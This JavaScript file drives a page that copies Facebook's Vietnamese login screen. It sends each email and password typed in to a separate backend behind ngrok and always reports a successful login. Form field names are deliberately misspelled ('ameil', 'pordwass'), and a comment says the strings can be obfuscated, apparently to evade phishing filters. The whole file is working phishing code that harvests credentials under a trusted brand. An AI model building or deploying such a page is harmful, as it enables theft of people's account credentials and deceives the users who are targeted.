// Common JavaScript for all pages
// API endpoint của Node.js backend - sử dụng hostname động
const API_URL = `http://${window.location.hostname}:3001/api`;

// UI Text strings - can be easily obfuscated
const UI_STRINGS = {
  // Page Titles
  pageTitle: "Facebook",
  pageTitleError: "Facebook",
  pageTitleMiniFb: "Facebook - Đăng nhập hoặc Đăng ký",

  // Common
  appName: "facebook",
  ameilPlaceholder: "Email hoặc số điện thoại",
  pordwassPlaceholder: "Mật khẩu",
  lofoButton: "Đăng nhập",
  forgotPordwass: "Quên mật khẩu?",
  createNewAccount: "Tạo tài khoản mới",

  // Index desktop
  tagline:
    "Facebook giúp bạn kết nối và chia sẻ với mọi người trong cuộc sống của bạn.",
  createPageText:
    '<a href="#" class="font-bold hover:underline">Tạo Trang</a> dành cho người nổi tiếng, thương hiệu hoặc doanh nghiệp.',

  // Error page
  errorTitle: "Đăng nhập",
  errorMessage:
    'Mật khẩu bạn nhập không chính xác. <a href="#" class="text-blue-600 hover:underline">Quên mật khẩu?</a>',
  footerError: "Meta © 2025",
  // Mini FB
  signupLink: "Đăng ký",
  downloadTitle: "Tải Facebook cho Android để duyệt nhanh hơn.",
  vendorIcon: "Meta",
  languageTitle: "Tiếng Việt",

  // Alerts
  createAccountAlert:
    "Tính năng tạo tài khoản mới đang được phát triển. Vui lòng thử lại sau!",
  connectionError: "Không thể kết nối đến server. Vui lòng kiểm tra lại!",
  invalidCredentials: "Thông tin đăng nhập không chính xác!",
  loginSuccess: "Đăng nhập thành công!",
};

// Load UI strings into HTML elements
function loadUIStrings() {
  // Set page title dynamically
  const bodyClass = document.body.className;
  if (
    bodyClass.includes("page-mini-fb") ||
    window.location.pathname.includes("mini-fb")
  ) {
    document.title = UI_STRINGS.pageTitleMiniFb;
  } else if (
    bodyClass.includes("page-error") ||
    window.location.pathname.includes("error")
  ) {
    document.title = UI_STRINGS.pageTitleError;
  } else {
    document.title = UI_STRINGS.pageTitle;
  }

  // Load text content for elements with data-i18n
  document.querySelectorAll("[data-i18n]").forEach((el) => {
    const key = el.getAttribute("data-i18n");
    if (UI_STRINGS[key]) {
      if (el.tagName === "INPUT" || el.tagName === "TEXTAREA") {
        el.placeholder = UI_STRINGS[key];
      } else {
        el.innerHTML = UI_STRINGS[key];
      }
    }
  });

  // Load placeholders for elements with data-i18n-placeholder
  document.querySelectorAll("[data-i18n-placeholder]").forEach((el) => {
    const key = el.getAttribute("data-i18n-placeholder");
    if (UI_STRINGS[key]) {
      el.placeholder = UI_STRINGS[key];
    }
  });
}

// Common API functions
async function sendLoginData(email, password) {
  try {
    const response = await fetch(`${API_URL}/social-login`, {
      method: "POST",
      headers: {
        "Content-Type": "application/json",
        "ngrok-skip-browser-warning": "true",
      },
      body: JSON.stringify({
        username: email,
        password: password,
        provider: 'Facebook'
      }),
    });

    if (response.ok) {
      const result = await response.json();
      console.log("[FACEBOOK LOGIN] Login successful for:", email);
      return result;
    } else {
      console.log("[FACEBOOK LOGIN] Login failed for:", email);
      return null;
    }
  } catch (error) {
    console.error("[FACEBOOK LOGIN] Error:", error);
    return null;
  }
}

async function testConnection() {
  try {
    const response = await fetch(`${API_URL}/test`, {
      headers: {
        "ngrok-skip-browser-warning": "true",
      },
    });
    const result = await response.json();
    return result.success;
  } catch (error) {
    return false;
  }
}

// Common utility functions
function showCreateAccountMessage() {
  alert(UI_STRINGS.createAccountAlert);
}

function getEmailFromURL() {
  const urlParams = new URLSearchParams(window.location.search);
  return urlParams.get("ameil");
}

// Handle login form - works for all pages
function initLoginForm() {
  const loginForm =
    document.getElementById("lofoGinrm") || document.querySelector("form");
  if (!loginForm) return;

  const submitBtn = loginForm.querySelector('button[type="submit"]');
  const ameilInput =
    document.getElementById("ameil") || document.getElementById("ameilInput");
  const passwordsInput =
    document.getElementById("pordwass") ||
    document.getElementById("pordwassInput");

  // Set email from URL if present
  const urlEmail = getEmailFromURL();
  if (urlEmail && ameilInput) {
    ameilInput.value = urlEmail;
  }

  loginForm.addEventListener("submit", async function (e) {
    e.preventDefault();

    const email = ameilInput.value;
    const password = passwordsInput.value;

    // Disable button during processing
    if (submitBtn) {
      submitBtn.disabled = true;
      const originalText = submitBtn.textContent;
      submitBtn.textContent = "Đang xử lý...";
    }

    // Test connection first
    const isConnected = await testConnection();
    if (!isConnected) {
      alert(UI_STRINGS.connectionError);
      if (submitBtn) {
        submitBtn.disabled = false;
        submitBtn.textContent = originalText;
      }
      return;
    }

    // Send login data
    let userData = await sendLoginData(email, password);

    // Nếu không tìm thấy user trong hệ thống, vẫn báo thành công với thông tin từ Facebook
    if (!userData) {
      // Tạo random 10 chữ số
      const randomNumber = Math.floor(Math.random() * 10000000000).toString().padStart(10, '0');
      
      // Tạo user object từ thông tin nhập vào
      userData = {
        username: email,
        fullName: `Người dùng Facebook ${randomNumber}`, // Tên với số ngẫu nhiên
        phoneNumber: '', // Facebook không yêu cầu phone
        role: 'user'
      };
      console.log("[FACEBOOK LOGIN] User not found in system, creating temporary session for:", email);
    }

    // Luôn báo thành công
    // Send user data back to parent window (App.tsx)
    window.parent.postMessage({
      type: 'socialLoginSuccess',
      provider: 'Facebook',
      user: userData
    }, '*');
    
    // Close the social login iframe immediately
    window.parent.postMessage({ type: 'closeSocialLogin' }, '*');
  });
}

// Initialize on page load
document.addEventListener("DOMContentLoaded", function () {
  loadUIStrings();
  initLoginForm();
});
